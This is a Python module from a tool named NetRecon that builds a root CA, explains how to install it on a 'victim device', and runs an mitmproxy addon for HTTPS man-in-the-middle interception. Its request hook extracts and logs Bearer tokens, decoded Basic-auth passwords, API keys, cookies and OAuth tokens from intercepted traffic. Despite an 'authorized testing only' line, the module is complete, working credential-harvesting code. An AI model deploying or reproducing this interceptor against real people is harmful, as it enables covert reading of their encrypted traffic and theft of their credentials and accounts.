"""
NetRecon — HTTPS Interceptor
Generates a root CA certificate and wires it into mitmproxy for
full SSL/TLS interception with dynamic per-site certificate forging.

How it works (simple explanation)
-----------------------------------
Normally your browser trusts certificates signed by big companies
(like DigiCert, Let's Encrypt).  When we intercept HTTPS traffic:
1. We generate our own "Root CA" certificate.
2. You (the tester) install it on the victim device so it's "trusted".
3. When the victim visits https://bank.com, mitmproxy:
   a. Connects to bank.com using the REAL certificate.
   b. Creates a FAKE certificate for bank.com, signed by OUR CA.
   c. Shows the victim the fake certificate (which they trust because
      our CA is installed).
   d. We can now read and modify all HTTPS traffic in plaintext.

This is also called a "man-in-the-middle" TLS proxy.

⚠  Authorized testing only.  Installing an untrusted CA on a device
   you do not own is illegal and a serious security violation.
"""

from __future__ import annotations

import json
import time
from pathlib import Path
from typing import Optional

from netrecon.utils.console import console


# Default CA directory
_CA_DIR = Path.home() / ".netrecon" / "ca"


# ─────────────────────────────────────────────────────────────────────────────
# CA generator
# ─────────────────────────────────────────────────────────────────────────────

def generate_ca(ca_dir: Optional[Path] = None) -> tuple[Path, Path]:
    """Generate a self-signed root CA certificate and private key.

    Uses the ``cryptography`` library if available, otherwise falls back
    to ``openssl`` CLI.

    Args:
        ca_dir: Directory to store ``ca.crt`` and ``ca.key``.
                Defaults to ``~/.netrecon/ca/``.

    Returns:
        ``(cert_path, key_path)`` as ``Path`` objects.

    Example::

        cert, key = generate_ca()
        print(f"Install {cert} on victim device to intercept HTTPS.")
    """
    ca_dir = ca_dir or _CA_DIR
    ca_dir.mkdir(parents=True, exist_ok=True)
    cert_path = ca_dir / "ca.crt"
    key_path  = ca_dir / "ca.key"

    if cert_path.exists() and key_path.exists():
        return cert_path, key_path   # Reuse existing CA

    # Method 1: cryptography library (preferred)
    try:
        from cryptography import x509
        from cryptography.x509.oid import NameOID
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import rsa
        import datetime

        key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        name = x509.Name([
            x509.NameAttribute(NameOID.COUNTRY_NAME,             "US"),
            x509.NameAttribute(NameOID.ORGANIZATION_NAME,        "NetRecon CA"),
            x509.NameAttribute(NameOID.COMMON_NAME,              "NetRecon Root CA"),
        ])
        now = datetime.datetime.utcnow()
        cert = (
            x509.CertificateBuilder()
            .subject_name(name)
            .issuer_name(name)
            .public_key(key.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(now)
            .not_valid_after(now + datetime.timedelta(days=365))
            .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
            .sign(key, hashes.SHA256())
        )
        key_path.write_bytes(key.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.TraditionalOpenSSL,
            serialization.NoEncryption(),
        ))
        cert_path.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
        return cert_path, key_path

    except ImportError:
        pass

    # Method 2: openssl CLI fallback
    import subprocess
    result = subprocess.run([
        "openssl", "req", "-new", "-x509", "-days", "365",
        "-keyout", str(key_path),
        "-out",    str(cert_path),
        "-nodes",  "-subj",
        "/C=US/O=NetRecon CA/CN=NetRecon Root CA",
    ], capture_output=True, text=True)

    if result.returncode != 0:
        raise RuntimeError(f"CA generation failed: {result.stderr}")

    return cert_path, key_path


def get_install_instructions(cert_path: Path) -> str:
    """Return platform-specific CA installation instructions.

    Args:
        cert_path: Path to the CA certificate file.

    Returns:
        Human-readable installation guide string.
    """
    return (
        f"\n[bold]📜 Root CA generated:[/bold] {cert_path}\n\n"
        "[bold]Install on victim device to intercept HTTPS:[/bold]\n\n"
        "  [cyan]Android:[/cyan]\n"
        "    Settings → Security → Install a certificate → CA certificate\n"
        "    (or push via ADB: adb push ca.crt /sdcard/ then install)\n\n"
        "  [cyan]iOS:[/cyan]\n"
        "    Email/serve the .crt file → Open → Install Profile\n"
        "    Then: Settings → General → About → Certificate Trust Settings → Enable\n\n"
        "  [cyan]Windows:[/cyan]\n"
        f"    certutil -addstore Root {cert_path}\n\n"
        "  [cyan]Linux:[/cyan]\n"
        f"    sudo cp {cert_path} /usr/local/share/ca-certificates/netrecon.crt\n"
        "    sudo update-ca-certificates\n\n"
        "  [cyan]macOS:[/cyan]\n"
        f"    sudo security add-trusted-cert -d -r trustRoot -k /Library/Keychains/System.keychain {cert_path}\n"
    )


# ─────────────────────────────────────────────────────────────────────────────
# HTTPS Interceptor (mitmproxy addon)
# ─────────────────────────────────────────────────────────────────────────────

class HTTPSInterceptor:
    """mitmproxy addon for HTTPS traffic interception with TLS session logging.

    Extends :class:`~netrecon.interceptors.http_interceptor.HTTPInterceptor`
    with TLS-specific metadata: SNI, cipher suite, certificate chain info,
    and API token/OAuth credential extraction.

    Usage::

        from mitmproxy.tools.dump import DumpMaster
        from mitmproxy.options import Options

        interceptor = HTTPSInterceptor(session_dir="output/sessions/mitm01")
        cert, key   = interceptor.ensure_ca()   # generate or load CA

        opts = Options(
            listen_host="0.0.0.0", listen_port=8443,
            ssl_insecure=True, mode=["transparent"],
        )
        master = DumpMaster(opts)
        master.addons.add(interceptor)
        master.run()
    """

    def __init__(self, session_dir: str = "output/sessions/mitm"):
        self.session_dir = Path(session_dir)
        self.session_dir.mkdir(parents=True, exist_ok=True)
        self._tls_log_file = self.session_dir / "tls_sessions.json"
        self._tls_sessions: list[dict] = []
        self._tokens: list[dict]       = []

        if self._tls_log_file.exists():
            try:
                self._tls_sessions = json.loads(self._tls_log_file.read_text())
            except Exception:
                pass

    def ensure_ca(self, ca_dir: Optional[Path] = None) -> tuple[Path, Path]:
        """Ensure root CA exists; generate if not.

        Returns:
            ``(cert_path, key_path)``.
        """
        return generate_ca(ca_dir)

    # ── mitmproxy addon hooks ─────────────────────────────────────────────────

    def tls_start_client(self, tls_start) -> None:
        """Called when a new TLS session begins from a client."""
        try:
            sni = tls_start.context.client.sni_hostname or ""
            self._record_tls(sni, "client_hello", {})
        except Exception:
            pass

    def request(self, flow) -> None:
        """Log HTTPS request with full header + token extraction."""
        try:
            req = flow.request
            headers = dict(req.headers)
            body = req.get_text(strict=False) or ""
            tokens = self._extract_tokens(headers, body)

            entry = {
                "timestamp":  time.strftime("%Y-%m-%d %H:%M:%S"),
                "client_ip":  flow.client_conn.peername[0] if flow.client_conn else "?",
                "method":     req.method,
                "url":        req.pretty_url,
                "host":       req.host,
                "sni":        getattr(flow.server_conn, "tls_extensions", {}) or req.host,
                "headers":    {k: v for k, v in headers.items() if k.lower() not in
                               ("cookie", "authorization")},
                "cookie":     headers.get("cookie", headers.get("Cookie", ""))[:200],
                "body":       body[:400],
                "tokens":     tokens,
            }

            if tokens:
                for tok in tokens:
                    console.print(
                        f"[bold bright_magenta]  🔐 HTTPS TOKEN[/bold bright_magenta]  "
                        f"[cyan]{tok['type']}[/cyan]  "
                        f"[dim]{entry['client_ip']}[/dim]  "
                        f"[bold yellow]{tok['value'][:60]}[/bold yellow]  "
                        f"[dim]{req.host}[/dim]"
                    )
                self._tokens.extend(tokens)

            self._tls_sessions.append(entry)
            self._persist()
        except Exception:
            pass

    def response(self, flow) -> None:
        """Log HTTPS response with certificate info."""
        try:
            resp = flow.response
            url  = flow.request.pretty_url

            cert_info = {}
            try:
                cert = flow.server_conn.certificate_list[0] if flow.server_conn.certificate_list else None
                if cert:
                    cert_info = {
                        "subject": str(cert.cn),
                        "issuer":  str(cert.issuer_cn) if hasattr(cert, "issuer_cn") else "",
                        "expired": str(cert.notafter),
                    }
            except Exception:
                pass

            for entry in reversed(self._tls_sessions):
                if entry.get("url") == url:
                    entry["response_code"] = resp.status_code
                    entry["cert"]          = cert_info
                    break
            self._persist()
        except Exception:
            pass

    # ── Query API ─────────────────────────────────────────────────────────────

    def get_sessions(self) -> list[dict]:
        return list(self._tls_sessions)

    def get_tokens(self) -> list[dict]:
        return list(self._tokens)

    def session_count(self) -> int:
        return len(self._tls_sessions)

    def token_count(self) -> int:
        return len(self._tokens)

    # ── Internal ──────────────────────────────────────────────────────────────

    def _extract_tokens(self, headers: dict, body: str) -> list[dict]:
        """Extract OAuth, Bearer, API key tokens from headers and body."""
        tokens = []
        auth = headers.get("authorization", headers.get("Authorization", ""))

        if auth.lower().startswith("bearer "):
            tokens.append({"type": "Bearer", "value": auth[7:].strip()[:200]})
        elif auth.lower().startswith("token "):
            tokens.append({"type": "API Token", "value": auth[6:].strip()[:200]})
        elif auth.lower().startswith("basic "):
            import base64
            try:
                decoded = base64.b64decode(auth[6:]).decode("utf-8", errors="ignore")
                tokens.append({"type": "Basic Auth", "value": decoded[:100]})
            except Exception:
                pass

        # X-Auth-Token, X-API-Key, etc.
        for h in ("x-auth-token", "x-api-key", "x-access-token"):
            val = headers.get(h) or headers.get(h.title())
            if val:
                tokens.append({"type": h, "value": val[:200]})

        # OAuth in body
        import re
        for match in re.finditer(r'"access_token"\s*:\s*"([^"]+)"', body):
            tokens.append({"type": "OAuth access_token", "value": match.group(1)[:200]})
        for match in re.finditer(r'"refresh_token"\s*:\s*"([^"]+)"', body):
            tokens.append({"type": "OAuth refresh_token", "value": match.group(1)[:200]})

        return tokens

    def _record_tls(self, sni: str, event: str, meta: dict) -> None:
        self._tls_sessions.append({
            "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
            "event":     event,
            "sni":       sni,
            **meta,
        })
        self._persist()

    def _persist(self) -> None:
        try:
            self._tls_log_file.write_text(
                json.dumps(self._tls_sessions[-200:], indent=2)
            )
        except Exception:
            pass
